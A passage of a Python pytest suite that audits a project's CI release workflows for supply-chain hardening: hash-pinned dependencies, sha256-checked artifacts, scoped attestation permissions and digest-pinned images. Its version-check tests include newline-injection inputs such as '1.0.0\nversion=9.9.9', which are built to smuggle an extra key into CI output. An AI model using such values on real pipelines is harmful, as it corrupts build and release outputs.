    names = {entry.split("==")[0].lower() for entry in re.findall(r"(?m)^([A-Za-z][^\s\\]*)",
                                                                    REQUIREMENTS.read_text(encoding="utf-8"))}
    assert {"pytest", "pytest-xdist", "execnet"} <= names
    installs = 0
    for path in WORKFLOWS:
        text = path.read_text(encoding="utf-8")
        installs += len(re.findall(r"pip install", text))
        assert pip_problems(text) == [], path.name
    assert installs >= 2  # release.yml's tests job and tests.yml


def test_the_release_tests_run_in_parallel_within_their_time_limit():
    body = _workflow_jobs()["tests"]
    runs = [line.strip() for line in body.splitlines() if line.strip().endswith("-m pytest -n auto")]
    assert len(runs) == 1 and runs[0].startswith("QT_QPA_PLATFORM=offscreen ")
    assert re.search(r"(?m)^    timeout-minutes: 30$", body)


def ci_test_problems(text):
    """tests.yml's test job: exactly one `pytest -n auto` run and a 30-minute limit (task 017 H2)."""
    jobs = {job: "\n".join(lines) for job, lines in _jobs(text).items()}
    body = jobs.get("test", "")
    problems = []
    runs = [line.strip() for line in body.splitlines() if "-m pytest" in line]
    if runs != ["run: QT_QPA_PLATFORM=offscreen python -m pytest -n auto"]:
        problems.append("the test job does not run pytest -n auto exactly once")
    if not re.search(r"(?m)^    timeout-minutes: 30$", body):
        problems.append("the test job has no 30-minute time limit")
    return problems


def test_the_ci_tests_run_in_parallel_within_their_time_limit():
    assert ci_test_problems((ROOT / ".github" / "workflows" / "tests.yml").read_text(encoding="utf-8")) == []


def test_proof_a_serial_or_unlimited_ci_test_job_is_caught():
    text = (ROOT / ".github" / "workflows" / "tests.yml").read_text(encoding="utf-8")
    serial = text.replace("python -m pytest -n auto", "python -m pytest")
    assert ci_test_problems(serial) == ["the test job does not run pytest -n auto exactly once"]
    unlimited = text.replace("    timeout-minutes: 30\n", "")
    assert ci_test_problems(unlimited) == ["the test job has no 30-minute time limit"]
    longer = text.replace("    timeout-minutes: 30\n", "    timeout-minutes: 360\n")
    assert ci_test_problems(longer) == ["the test job has no 30-minute time limit"]


def test_proof_unpinned_test_dependencies_are_caught():
    assert pip_problems('        run: python -m pip install ".[test]"\n') == ['unpinned: pip install ".[test]"']
    assert pip_problems("pip install --require-hashes -r .github/requirements-test.txt .\n") != []
    assert requirements_problems("pytest==9.2.0\n") == ["pytest==9.2.0: no sha256 hash"]
    assert requirements_problems("pytest>=9 \\\n    --hash=sha256:" + "a" * 64 + "\n") == ["pytest>=9: not pinned with =="]


def download_problems(text):
    problems = []
    for job, body in _jobs(text).items():
        for step in _downloads("\n".join(body)):
            if "pattern:" in step or "merge-multiple" in step:
                problems.append(f"{job}: a download by pattern")
            if not re.search(r"(?m)^          name: [a-z][a-z0-9-]*$", step):
                problems.append(f"{job}: a download without an exact name")
    return problems


def test_every_artifact_is_downloaded_by_its_exact_name():
    text = WORKFLOW.read_text(encoding="utf-8")
    assert download_problems(text) == []
    assert "pattern:" not in text and "merge-multiple" not in text


def test_proof_a_pattern_download_is_caught():
    text = WORKFLOW.read_text(encoding="utf-8")
    mutated = text.replace("          name: package-arch\n          path: ${{ runner.temp }}/arch\n",
                           "          pattern: package-*\n          merge-multiple: true\n"
                           "          path: ${{ runner.temp }}/arch\n", 1)
    assert mutated != text
    assert {problem.split(":")[0] for problem in download_problems(mutated)} == {"verify"}


# Which job made each artifact (one file each), and the output that carries its sha256.
ARTIFACT_MAKERS = {"source": ("source", "sha256"), "package-arch": ("arch-build", "sha256"),
                   "package-fedora": ("fedora-build", "sha256"), "package-ubuntu": ("ubuntu-build", "sha256"),
                   "package-hyprland": ("hyprland-build", "sha256")}
# The file and sha256 outputs every build job must have.
BUILD_OUTPUTS = {"arch-build": ("file", "sha256"), "fedora-build": ("file", "sha256"),
                 "ubuntu-build": ("file", "sha256"), "hyprland-build": ("file", "sha256")}


def sha256_problems(jobs):
    problems = []
    for build, outputs in BUILD_OUTPUTS.items():
        for output in outputs:
            if f"      {output}: ${{{{ steps.package.outputs.{output} }}}}" not in jobs[build]:
                problems.append(f"{build}: no {output} output")
    for job, body in jobs.items():
        steps = _steps(body) if "\n    steps:\n" in body else []
        downloaded = [re.search(r"(?m)^          name: (\S+)$", step).group(1) for step in _downloads(body)]
        for artifact in downloaded:
            if artifact not in ARTIFACT_MAKERS:
                problems.append(f"{job}: {artifact} has no known maker")
                continue
            maker, output = ARTIFACT_MAKERS[artifact]
            if maker == job:
                continue
            if f"${{{{ needs.{maker}.outputs.{output} }}}}" not in body:
                problems.append(f"{job}: {artifact} is not checked against needs.{maker}.outputs.{output}")
        if downloaded and not any(SHA256_CHECK in step for step in steps):
            problems.append(f"{job}: downloads are never checked")
        # The check comes before anything unpacks, installs or publishes the files.
        checks = [index for index, step in enumerate(steps) if SHA256_CHECK in step]
        uses = [index for index, step in enumerate(steps)
                if re.search(r"tar -xzf|pacman -U|dnf -y install \"/tmp/package|apt-get install -y \"/tmp/package"
                             r"|attest-build-provenance|" + re.escape(RELEASE_CLI), step)]
        if downloaded and uses and (not checks or min(checks) > min(uses)):
            problems.append(f"{job}: a download is used before it is checked")
    return problems


def test_every_download_is_checked_against_the_makers_sha256_output():
    jobs = _workflow_jobs()
    assert sha256_problems(jobs) == []
    # The verify and publish jobs take the four packages and the tarball by their outputs.
    for job in ("verify", "publish"):
        assert len(re.findall(r"(?m)^          take \w+ ", jobs[job])) == 5
        for distro in ("ARCH", "FEDORA", "UBUNTU", "APP"):
            assert f'"${distro}_FILE" "${distro}_SHA256"' in jobs[job]
        assert 'take source "hearthwire-$VERSION.tar.gz" "$SOURCE_SHA256"' in jobs[job]


def test_proof_an_unchecked_download_is_caught():
    jobs = _workflow_jobs()
    unchecked = dict(jobs, **{"fedora-test": jobs["fedora-test"].replace(
        "      PACKAGE_SHA256: ${{ needs.fedora-build.outputs.sha256 }}\n", "")})
    assert sha256_problems(unchecked) == [
        "fedora-test: package-fedora is not checked against needs.fedora-build.outputs.sha256"]
    blind = dict(jobs, **{"arch-test": jobs["arch-test"].replace(SHA256_CHECK, "true")})
    assert "arch-test: downloads are never checked" in sha256_problems(blind)
    no_output = dict(jobs, **{"ubuntu-build": jobs["ubuntu-build"].replace(
        "      sha256: ${{ steps.package.outputs.sha256 }}\n", "")})
    assert sha256_problems(no_output) == ["ubuntu-build: no sha256 output"]
    # Task 027: the migration test checks each of its downloads like every other job.
    migration = dict(jobs, **{"migration-test": jobs["migration-test"].replace(
        "      APP_SHA256: ${{ needs.hyprland-build.outputs.sha256 }}\n", "")})
    assert sha256_problems(migration) == [
        "migration-test: package-hyprland is not checked against needs.hyprland-build.outputs.sha256"]
    # 1.2's helper package artifact has no maker any more.
    helper = dict(jobs, **{"arch-test": jobs["arch-test"].replace("          name: package-arch\n",
                                                                  "          name: package-arch-helper\n")})
    assert "arch-test: package-arch-helper has no known maker" in sha256_problems(helper)
    app = dict(jobs, **{"hyprland-test": jobs["hyprland-test"].replace(
        "      APP_SHA256: ${{ needs.hyprland-build.outputs.sha256 }}\n", "")})
    assert sha256_problems(app) == [
        "hyprland-test: package-hyprland is not checked against needs.hyprland-build.outputs.sha256"]
    # Task 025: the release jobs take the app package by its build's sha256 too.
    released = dict(jobs, publish=jobs["publish"].replace(
        "      APP_SHA256: ${{ needs.hyprland-build.outputs.sha256 }}\n", ""))
    assert sha256_problems(released) == [
        "publish: package-hyprland is not checked against needs.hyprland-build.outputs.sha256"]
    unknown = dict(jobs, verify=jobs["verify"].replace("name: package-ubuntu\n", "name: package-other\n", 1))
    assert "verify: package-other has no known maker" in sha256_problems(unknown)


def _check_version(stdin, *arguments):
    completed = subprocess.run([sys.executable, "-I", str(CHECK_VERSION), *arguments], input=stdin,
                               capture_output=True, text=True, timeout=30, check=False)
    return completed.returncode, completed.stdout


@pytest.mark.parametrize("version", ["1.0.0\nversion=9.9.9", "1.0.0 ", "1.0", "1.0.0.1", "v1.0.0", "1.0.0rc1",
                                     "01.0.0x", "", "1.0.0\n"])
def test_the_version_check_refuses_anything_but_x_y_z(version):
    pyproject = "[project]\nversion = " + json.dumps(version) + "\n"
    assert _check_version(pyproject) == (1, "")


@pytest.mark.parametrize("tag", ["1.0.0", "v1.0.0\n", "v1.0.0x", "v1.0", "refs/tags/v1.0.0", "v1.0.0\nx=y", ""])
def test_the_tag_must_be_exactly_v_and_the_version(tag):
    pyproject = (ROOT / "pyproject.toml").read_text(encoding="utf-8")
    assert _check_version(pyproject, "--tag", tag) == (1, "")


def test_the_version_check_accepts_the_release():
    pyproject = (ROOT / "pyproject.toml").read_text(encoding="utf-8")
    version = _pyproject_version()
    assert _check_version(pyproject) == (0, version + "\n")
    assert _check_version(pyproject, "--tag", "v" + version) == (0, version + "\n")


def test_proof_the_old_glob_let_a_newline_through():
    import fnmatch

    assert fnmatch.fnmatchcase("1.0.0\nversion=9.9.9", "[0-9]*.[0-9]*.[0-9]*")
    assert _check_version('[project]\nversion = "1.0.0\\nversion=9.9.9"\n') == (1, "")


def test_every_version_and_tag_check_uses_the_strict_checker():
    jobs = _workflow_jobs()
    assert 'python3 -I packaging/check-version.py --tag "$REF_NAME" < pyproject.toml' in jobs["source"]
    assert 'python3 -I packaging/check-version.py --tag "$TAG" < pyproject.toml' in jobs["verify"]
    assert '[ "$REF_TYPE" = tag ]' in jobs["source"]
    script = (PACKAGING / "source-archive.sh").read_text(encoding="utf-8")
    assert 'git -C "$repository" show "$commit:packaging/check-version.py"' in script
    assert '| python3 -I "$checker"' in script
    assert "[0-9]*.[0-9]*.[0-9]*" not in script + WORKFLOW.read_text(encoding="utf-8")
    # The version is written to $GITHUB_OUTPUT only after the check.
    source = jobs["source"]
    assert source.index("check-version.py") < source.index('echo "version=$version" >> "$GITHUB_OUTPUT"')


ANCESTOR = 'git merge-base --is-ancestor "$commit" refs/remotes/origin/main'
PEEL = 'commit=$(git rev-parse --verify "$GITHUB_SHA^{commit}")'


def ancestor_problems(body):
    problems = []
    if "fetch-depth: 0" not in body:
        problems.append("main's history is not fetched")
    step = next((step for step in _steps(body) if ANCESTOR in step), None)
    if step is None:
        problems.append("no ancestor check")
    elif PEEL not in step or step.index(PEEL) > step.index(ANCESTOR):
        problems.append("the ancestor check does not use the peeled commit")
    elif not re.search(r'if \[ "\$EVENT_NAME" = push \]; then\n(?:.*\n)*?\s*' + re.escape(ANCESTOR) + r" \\\n"
                       r"\s*\|\| \{ [^\n]*exit 1; \}", step):
        problems.append("the ancestor check does not stop a tag push")
    elif body.index(ANCESTOR) > body.index("packaging/source-archive.sh"):
        problems.append("the tarball is made before the ancestor check")
    return problems


def test_a_tag_push_must_be_on_main():
    assert ancestor_problems(_workflow_jobs()["source"]) == []


def test_proof_a_missing_ancestor_check_is_caught():
    body = _workflow_jobs()["source"]
    assert ancestor_problems(body.replace(ANCESTOR, "true")) == ["no ancestor check"]
    assert ancestor_problems(body.replace("fetch-depth: 0", "fetch-depth: 1")) == ["main's history is not fetched"]
    soft = body.replace('|| { echo "::error::The tagged commit is not on main"; exit 1; }', "|| true")
    assert ancestor_problems(soft) == ["the ancestor check does not stop a tag push"]


def provenance_problems(jobs):
    problems = []
    for job, body in jobs.items():
        grants = re.findall(r"(?m)^      (id-token|attestations): write$", body)
        if job == "publish":
            if sorted(grants) != ["attestations", "id-token"]:
                problems.append("the release job lacks id-token or attestations write")
        elif grants:
            problems.append(f"{job}: grants {', '.join(sorted(grants))} write")
        if job != "publish" and "attest-build-provenance" in body:
            problems.append(f"{job}: attests")
    release = _steps(jobs["publish"])
    attest = [index for index, step in enumerate(release) if "uses: actions/attest-build-provenance@" in step]
    create = [index for index, step in enumerate(release) if RELEASE_CLI + " create" in step]
    if len(attest) != 1:
        problems.append("the release files are not attested exactly once")
    elif not create or attest[0] > create[0]:
        problems.append("the release is created before its files are attested")
    else:
        for name in ("arch-build", "fedora-build", "ubuntu-build", "hyprland-build"):
            if f"${{{{ needs.{name}.outputs.file }}}}" not in release[attest[0]]:
                problems.append(f"the {name} package is not attested")
        for name in ("hearthwire-${{ needs.source.outputs.version }}.tar.gz", "PKGBUILD-hearthwire",
                     "PKGBUILD-hearthwire-hyprland"):
            if not re.search(r"(?m)/release/" + re.escape(name) + "$", release[attest[0]]):
                problems.append(f"{name} is not attested")
        if "/release/SHA256SUMS" not in release[attest[0]]:
            problems.append("SHA256SUMS is not attested")
    return problems


def test_provenance_permissions_are_on_the_release_job_only():
    text = WORKFLOW.read_text(encoding="utf-8")
    assert provenance_problems(_workflow_jobs()) == []
    head = text.split("\njobs:", 1)[0]
    assert "id-token" not in head and "attestations" not in head
    assert re.search(r"uses: actions/attest-build-provenance@[0-9a-f]{40} # v\d+\.\d+\.\d+", text)


def test_proof_provenance_permissions_elsewhere_are_caught():
    jobs = _workflow_jobs()
    leaky = dict(jobs, tests=jobs["tests"].replace("      contents: read\n",
                                                   "      contents: read\n      id-token: write\n", 1))
    assert provenance_problems(leaky) == ["tests: grants id-token write"]
    missing = dict(jobs, publish=jobs["publish"].replace("      attestations: write\n", ""))
    assert provenance_problems(missing) == ["the release job lacks id-token or attestations write"]
    unattested = dict(jobs, publish=jobs["publish"].replace("uses: actions/attest-build-provenance@", "uses: x/y@"))
    assert provenance_problems(unattested) == ["the release files are not attested exactly once"]
    no_recipe = dict(jobs, publish=jobs["publish"].replace(
        "            ${{ runner.temp }}/release/PKGBUILD-hearthwire-hyprland\n", ""))
    assert provenance_problems(no_recipe) == ["PKGBUILD-hearthwire-hyprland is not attested"]
    no_widget = dict(jobs, publish=jobs["publish"].replace(
        "            ${{ runner.temp }}/release/${{ needs.arch-build.outputs.file }}\n", ""))
    assert provenance_problems(no_widget) == ["the arch-build package is not attested"]
    no_app = dict(jobs, publish=jobs["publish"].replace(
        "            ${{ runner.temp }}/release/${{ needs.hyprland-build.outputs.file }}\n", ""))
    assert provenance_problems(no_app) == ["the hyprland-build package is not attested"]


def rebuild_problems(jobs):
    """The verify job checks out again, rebuilds and compares, on every run; publish waits for it."""
    problems = []
    body = jobs["verify"]
    steps = _steps(body)
    rebuild = [index for index, step in enumerate(steps)
               if "packaging/source-archive.sh" in step and "cmp -- " in step and SHA256_CHECK in step]
    if not re.search(r"uses: actions/checkout@", steps[0]):
        problems.append("the verify job does not check out the commit first")
    if len(rebuild) != 1:
        problems.append("the tarball is not rebuilt and compared")
    if re.search(r"(?m)^    if:", body) or any(re.search(r"(?m)^        if:", step) for step in steps):
        problems.append("the verify job does not run on a dry run")
    if not re.search(r"(?m)^    needs: \[[^]]*\bverify\b", jobs["publish"]):
        problems.append("publish does not wait for verify")
    return problems


def test_the_verify_job_rebuilds_the_tarball_on_every_run():
    assert rebuild_problems(_workflow_jobs()) == []


def test_proof_a_verify_job_without_the_rebuild_or_the_dry_run_is_caught():
    jobs = _workflow_jobs()
    assert rebuild_problems(dict(jobs, verify=jobs["verify"].replace('cmp -- "$rebuilt"', 'true "$rebuilt"'))) == [
        "the tarball is not rebuilt and compared"]
    tag_only = jobs["verify"].replace("    runs-on: ubuntu-24.04\n", f"    if: {TAG_PUSH}\n    runs-on: ubuntu-24.04\n", 1)
    assert rebuild_problems(dict(jobs, verify=tag_only)) == ["the verify job does not run on a dry run"]
    unordered = jobs["publish"].replace(", verify]", "]", 1)
    assert rebuild_problems(dict(jobs, publish=unordered)) == ["publish does not wait for verify"]


def test_the_tarball_is_reproducible_for_the_same_commit(tmp_path):
    # Two archives of HEAD, the way source-archive.sh makes them, are the same bytes.
    if shutil.which("git") is None or not (ROOT / ".git").exists():
        pytest.skip("not a git checkout")
    archives = []
    for name in ("a.tar.gz", "b.tar.gz"):
        output = tmp_path / name
        completed = subprocess.run(
            ["git", "-C", str(ROOT), "-c", "tar.tar.gz.command=gzip -cn", "archive", "--format=tar.gz",
             "--prefix=hearthwire-test/", f"--output={output}", "HEAD"],
            capture_output=True, timeout=120, check=False)
        if completed.returncode != 0:
            pytest.skip("git archive is not usable here")
        archives.append(output.read_bytes())
    assert archives[0] == archives[1]
    script = (PACKAGING / "source-archive.sh").read_text(encoding="utf-8")
    assert '-c tar.tar.gz.command="gzip -cn" archive' in script


def plain_scalar_problems(text):
    """Plain (unquoted, one-line) values holding ": " or " #", which YAML misreads."""
    problems = []
    for number, line in enumerate(text.splitlines(), 1):
        match = re.fullmatch(r"\s*(?:- )?[A-Za-z_-]+: (.*)", line)
        if not match:
            continue
        value = match.group(1)
        if value[:1] in ("|", ">", '"', "'", "[", "{", "&", "*", "!") or value.startswith("${{"):
            continue
        body = value.split(" # ", 1)[0] if re.search(r"@[0-9a-f]{40} # ", value) else value
        if ": " in body or body.endswith(":"):
            problems.append(f"line {number}: {line.strip()}")
    return problems


def test_no_workflow_has_a_plain_value_yaml_would_misread():
    for path in WORKFLOWS:
        assert plain_scalar_problems(path.read_text(encoding="utf-8")) == [], path.name


def test_proof_a_colon_in_a_plain_run_value_is_caught():
    line = "        run: python -m pip install --only-binary=:all: -r x.txt"
    assert plain_scalar_problems(line) == ["line 1: run: python -m pip install --only-binary=:all: -r x.txt"]
    assert plain_scalar_problems("        run: |\n          pip install --only-binary=:all: -r x\n") == []


# --- second audit and the dry-run failure ------------------------------------------------------------


def runner_problems(text):
    problems = []
    labels = re.findall(r"(?m)^\s*runs-on:\s*(.+?)\s*$", text)
    if not labels:
        problems.append("no runs-on")
    for label in labels:
        if "latest" in label:
            problems.append(f"a moving image: {label}")
        elif label != "ubuntu-24.04":
            problems.append(f"not the fixed image: {label}")
    return problems


def test_every_job_runs_on_the_fixed_ubuntu_24_04_image():
    for path in WORKFLOWS:
        assert runner_problems(path.read_text(encoding="utf-8")) == [], path.name


def test_proof_a_latest_runner_is_caught():
    assert runner_problems("    runs-on: ubuntu-latest\n") == ["a moving image: ubuntu-latest"]
    assert runner_problems("    runs-on: ubuntu-22.04\n") == ["not the fixed image: ubuntu-22.04"]


def python_problems(body):
    problems = []
    setup = [step for step in _steps(body) if "uses: actions/setup-python@" in step]
    if len(setup) != 1:
        return ["the tests job does not set up a pinned Python"]
    step = setup[0]
    if 'python-version: "3.14"' not in step:
        problems.append("not Python 3.14")
    if "update-environment: false" not in step or re.search(r"(?m)^\s+cache:", step):
        problems.append("the Python setup persists or caches something")
    run = "\n".join(s for s in _steps(body) if "pytest" in s)
    if "PYTHON: ${{ steps.python.outputs.python-path }}" not in run or '"$PYTHON" -m venv' not in run:
        problems.append("the tests do not run with that interpreter")
    if "sys.version_info[:2] != (3, 14)" not in run:
        problems.append("the interpreter's version is not checked")
    return problems


def test_the_release_tests_run_on_a_pinned_python_3_14():
    assert python_problems(_workflow_jobs()["tests"]) == []


def test_proof_an_unpinned_python_is_caught():
    body = _workflow_jobs()["tests"]
    assert python_problems(body.replace('python-version: "3.14"', 'python-version: "3.x"')) == ["not Python 3.14"]
    assert python_problems(body.replace('"$PYTHON" -m venv', 'python3 -m venv')) == [
        "the tests do not run with that interpreter"]
    assert python_problems(body.replace("update-environment: false", "cache: pip")) == [
        "the Python setup persists or caches something"]


def peel_problems(text):
    """Every commit comparison with $GITHUB_SHA or HEAD uses the peeled ``^{commit}``."""
    problems = []
    for call in re.findall(r"git rev-parse[^)\n]*", text):
        if ("GITHUB_SHA" in call or "HEAD" in call) and "^{commit}" not in call:
            problems.append(f"not peeled: {call.strip()}")
    if re.search(r'= "\$GITHUB_SHA" \]', text):
        problems.append("compares with the unpeeled $GITHUB_SHA")
    return problems


def test_commit_comparisons_use_the_peeled_commit():
    text = WORKFLOW.read_text(encoding="utf-8")
    assert peel_problems(text) == []
    assert '''"$(git rev-parse --verify 'HEAD^{commit}')" = "$(git rev-parse --verify "$GITHUB_SHA^{commit}")"''' in text
    assert peel_problems((PACKAGING / "source-archive.sh").read_text(encoding="utf-8")) == []


def test_proof_an_unpeeled_comparison_is_caught():
    assert peel_problems('[ "$(git rev-parse HEAD)" = "$GITHUB_SHA" ]') == [
        "not peeled: git rev-parse HEAD", "compares with the unpeeled $GITHUB_SHA"]


# Left sides of a pipe that were checked under pipefail: each either succeeds
# or should fail the step (namcap failing is a real failure).
PIPE_SOURCES = {"printf", "sha256sum", "namcap", "echo", "cat"}


def run_scripts(text):
    """The shell lines of every ``run:`` value (block or one line), continuations joined."""
    lines = text.splitlines()
    scripts = []
    index = 0
    while index < len(lines):
        match = re.fullmatch(r"(\s*)(?:- )?run: (.*)", lines[index])
        index += 1
        if not match:
            continue
        indent, value = len(match.group(1)), match.group(2)
        if value.strip() not in ("|", "|-", ">", ">-"):
            scripts.append(value)
            continue
        block = []
        while index < len(lines) and (not lines[index].strip() or len(lines[index]) - len(lines[index].lstrip()) > indent):
            block.append(lines[index].strip())
            index += 1
        scripts.append("\n".join(block))
    return [line for script in scripts for line in re.sub(r"\\\n\s*", " ", script).splitlines()]


def _without_case_patterns(line):
    """Drop case patterns (``a | b)``), whose bars are not pipes, and quoted text."""
    line = re.sub(r"\bcase\b.*?\bin\b[^)]*\)", "", line)
    line = re.sub(r"^\s*[^$()'\"]*(?:\"[^\"]*\")?[^$()'\"]*\)", "", line)
    return re.sub(r"'[^']*'|\"(?:[^\"\\]|\\.)*\"", '""', line)


def pipefail_problems(text):
    problems = []
    head, _, body = text.partition("\njobs:")
    # A workflow with no run steps (e.g. Scorecard, whose publish check refuses a top-level
    # defaults block) has nothing for pipefail to guard; every other one needs bash -eo pipefail.
    has_run_steps = re.search(r"(?m)^\s+(-\s+)?run:", text) is not None
    if has_run_steps and not re.search(r"(?m)^defaults:\n  run:\n    shell: bash$", head):
        problems.append("no workflow-wide shell: bash (pipefail)")
    if re.search(r"(?m)^\s+shell:", body):
        problems.append("a step overrides the shell")
    for line in run_scripts(text):
        if line.lstrip().startswith("#"):
            continue
        plain = _without_case_patterns(line)
        segments = re.split(r"(?<!\|)\|(?!\|)", plain)
        for segment in segments[:-1]:
            piece = re.split(r"\$\(|;|&&|\|\||\bthen\b|\bdo\b", segment)[-1].strip()
            word = piece.split()[0] if piece else ""
            if word not in PIPE_SOURCES:
                problems.append(f"an unreviewed pipe from {word}: {line.strip()}")
        if re.search(r"\bgrep\b", plain) and not re.search(r"\bif\s+(!\s+)?grep\b|\bgrep\b[^\n]*\|\|", plain):
            problems.append(f"a grep whose no-match status would fail the step: {line.strip()}")
    return problems


def test_pipefail_rule_still_bites_on_a_workflow_with_run_steps():
    bare = "on: push\npermissions: {}\njobs:\n  a:\n    runs-on: x\n    steps:\n      - run: echo hi\n"
    assert "no workflow-wide shell: bash (pipefail)" in pipefail_problems(bare)
    no_run = "on: push\npermissions: {}\njobs:\n  a:\n    runs-on: x\n    steps:\n      - uses: a/b@0\n"
    assert pipefail_problems(no_run) == []


def test_every_pipe_is_safe_under_pipefail():
    for path in WORKFLOWS:
        assert pipefail_problems(path.read_text(encoding="utf-8")) == [], path.name


def test_proof_pipefail_hazards_are_caught():
    head = "defaults:\n  run:\n    shell: bash\n\njobs:\n"
    assert pipefail_problems(head + "        run: |\n          grep -v x file | wc -l\n") == [
        "an unreviewed pipe from grep: grep -v x file | wc -l",
        "a grep whose no-match status would fail the step: grep -v x file | wc -l"]
    assert pipefail_problems("jobs:\n        run: echo ok\n") == ["no workflow-wide shell: bash (pipefail)"]
    assert pipefail_problems(head + "        shell: sh\n") == ["a step overrides the shell"]
    assert pipefail_problems(head + "          if grep -q ' E: ' /tmp/x; then exit 1; fi\n") == []


DIGEST = re.compile(r"[a-z0-9./-]+@sha256:[0-9a-f]{64} # [a-z0-9./-]+:[\w.-]+")


def image_problems(text):
    problems = []
    for value in re.findall(r"(?m)^\s*(?:container|image):\s*(.+?)\s*$", text):
        if not DIGEST.fullmatch(value):
            problems.append(f"not pinned by digest: {value}")
    return problems


def test_every_container_image_is_pinned_by_digest():
    text = WORKFLOW.read_text(encoding="utf-8")
    assert image_problems(text) == []
    tags = set(re.findall(r"(?m)^\s*container: \S+ # (\S+)$", text))
    assert tags == {"archlinux:base-devel", "archlinux:latest", "fedora:44", "fedora:43", "ubuntu:26.04"}
    for path in WORKFLOWS:
        assert image_problems(path.read_text(encoding="utf-8")) == [], path.name


def test_proof_a_tag_only_image_is_caught():
    assert image_problems("    container: fedora:44\n") == ["not pinned by digest: fedora:44"]
    assert image_problems("    container: fedora@sha256:" + "a" * 64 + "\n") != []  # no tag comment
    assert image_problems("      image: ubuntu@sha256:abc # ubuntu:26.04\n") != []


GUARD = re.compile(r"^\s*\[ [^\n]*\] && \[ [^\n]*\]\s*$")


def guard_problems(text):
    """A ``[ a ] && [ b ]`` line on its own doesn't stop a -e script when ``[ a ]`` fails."""
    return [f"line {number}: {line.strip()}" for number, line in enumerate(text.splitlines(), 1)
            if GUARD.match(line)]


def test_no_and_chained_test_is_used_as_a_guard():
    for path in [*WORKFLOWS, *sorted(PACKAGING.glob("*.sh"))]:
        assert guard_problems(path.read_text(encoding="utf-8")) == [], path.name


def test_proof_an_and_chained_guard_is_caught():
    assert guard_problems('          [ "$#" -eq 1 ] && [ -f "$1" ]\n') == ['line 1: [ "$#" -eq 1 ] && [ -f "$1" ]']
    assert guard_problems('          if [ "$#" -eq 1 ] && [ -f "$1" ]; then\n') == []
    assert guard_problems('          [ "$#" -eq 1 ] || exit 1\n') == []


def order_problems(jobs):
    problems = []
    source = jobs["source"]
    if '[ -f "packaging/RELEASE_NOTES-$version.md" ] || {' not in source:
        problems.append("the source job does not check the release notes")
    elif source.index("RELEASE_NOTES-$version.md") > source.index('echo "version=$version" >> "$GITHUB_OUTPUT"'):
        problems.append("the release notes are checked after the version is published")
    steps = _steps(jobs["publish"])

    def index(pattern):
        found = [number for number, step in enumerate(steps) if re.search(pattern, step)]
        return found[0] if found else None

    checks = index(re.escape(SHA256_CHECK))
    existing = index(re.escape(API_CLI) + r" --method GET[^\n]*\n?[^\n]*releases|select\(\.tag_name == env\.TAG\)")
    attest = index(r"uses: actions/attest-build-provenance@")
    create = index(re.escape(RELEASE_CLI) + " create")
    if existing is None:
        problems.append("no check for an existing release or draft")
    elif None in (checks, attest, create) or not checks < existing < attest < create:
        problems.append("publish does not check, then refuse duplicates, then attest, then create")
    return problems


def test_attest_only_after_the_last_check_that_can_fail():
    assert order_problems(_workflow_jobs()) == []
    step = next(step for step in _steps(_workflow_jobs()["publish"]) if "select(.tag_name == env.TAG)" in step)
    assert 'if [ -n "$existing" ]; then' in step and "exit 1" in step


def test_proof_a_wrong_publish_order_is_caught():
    jobs = _workflow_jobs()
    steps = _steps(jobs["publish"])
    head, body = jobs["publish"].split("\n    steps:\n", 1)
    existing = next(step for step in steps if "select(.tag_name == env.TAG)" in step)
    attest = next(step for step in steps if "attest-build-provenance@" in step)
    swapped = body.replace(existing, "@@E@@").replace(attest, existing).replace("@@E@@", attest)
    assert order_problems(dict(jobs, publish=head + "\n    steps:\n" + swapped)) == [
        "publish does not check, then refuse duplicates, then attest, then create"]
    assert order_problems(dict(jobs, publish=jobs["publish"].replace(existing, ""))) == [
        "no check for an existing release or draft"]
    late = jobs["source"].replace('[ -f "packaging/RELEASE_NOTES-$version.md" ] || {', "{ true; } || {")
    assert order_problems(dict(jobs, source=late)) == ["the source job does not check the release notes"]


def fedora_43_problems(jobs, notes):
    claims = "Fedora**: 43 and 44" in re.sub(r"\s+", " ", notes) or "(Fedora 43 and 44)" in notes
    job = jobs.get("fedora-43-test")
    if job is None:
        return ["the release notes claim Fedora 43 without a Fedora 43 install test"] if claims else []
    problems = []
    if _image_tag(job) != "fedora:43":
        problems.append("the Fedora 43 job does not run Fedora 43")
    for needed in ("name: package-fedora", "${{ needs.fedora-build.outputs.sha256 }}", SHA256_CHECK,
                   "packaging/check-install.sh", "needs: [source, fedora-build]"):
        if needed not in job:
            problems.append(f"the Fedora 43 job lacks {needed}")
    if not re.search(r"(?m)^    needs: \[[^]]*\bfedora-43-test\b", jobs["verify"]):
        problems.append("verify does not wait for the Fedora 43 test")
    return problems


def test_fedora_43_is_install_tested_with_the_same_rpm():
    notes = (PACKAGING / f"RELEASE_NOTES-{_pyproject_version()}.md").read_text(encoding="utf-8")
    assert fedora_43_problems(_workflow_jobs(), notes) == []


def test_proof_an_untested_fedora_43_claim_is_caught():
    notes = (PACKAGING / f"RELEASE_NOTES-{_pyproject_version()}.md").read_text(encoding="utf-8")
    jobs = dict(_workflow_jobs())
    del jobs["fedora-43-test"]
    assert fedora_43_problems(jobs, notes) == ["the release notes claim Fedora 43 without a Fedora 43 install test"]
    jobs = _workflow_jobs()
    other = dict(jobs, **{"fedora-43-test": jobs["fedora-43-test"].replace("# fedora:43", "# fedora:44")})
    assert fedora_43_problems(other, notes) == ["the Fedora 43 job does not run Fedora 43"]


HOME_PATH = re.compile(r"/home/[A-Za-z0-9._-]+/")


def content_problems(name, text):
    problems = [f"{name}: a home folder path" for _ in HOME_PATH.findall(text)][:1]
    problems += [f"{name}: email {found}" for found in sorted(set(EMAIL.findall(text))) if found != ALLOWED_EMAIL]
    return problems


def _archived_texts(vendored=False):
    """(name, text) of every text file a commit of this tree would put in the archive.

    vendor/ (task 034) is third-party source, byte for byte as on crates.io (cargo checks
    each file against .cargo-checksum.json), so its authors' addresses are not ours to
    remove; it is read only with vendored=True, for the check below."""
    candidates = _would_be_committed()
    kept = sorted(name for name in candidates - _export_ignored(candidates)
                  if name.startswith("vendor/") == vendored)
    for name in kept:
        try:
            yield name, (ROOT / name).read_text(encoding="utf-8")
        except (UnicodeDecodeError, IsADirectoryError, FileNotFoundError):
            continue  # Images and other binary files.


def test_no_archived_file_has_a_home_path_or_a_personal_email():
    problems = [problem for name, text in _archived_texts() for problem in content_problems(name, text)]
    assert problems == []
    names = {name for name, _ in _archived_texts()}
    assert "README.md" in names and "src/hearthwire/cli.py" in names
    assert not {name for name in names if name.startswith("docs/superpowers/")}


def test_no_vendored_file_has_this_machines_home_path():
    # vendor/ keeps its third-party authors' addresses (above), but nothing of the machine
    # that vendored it: no file may name the running user's home folder.
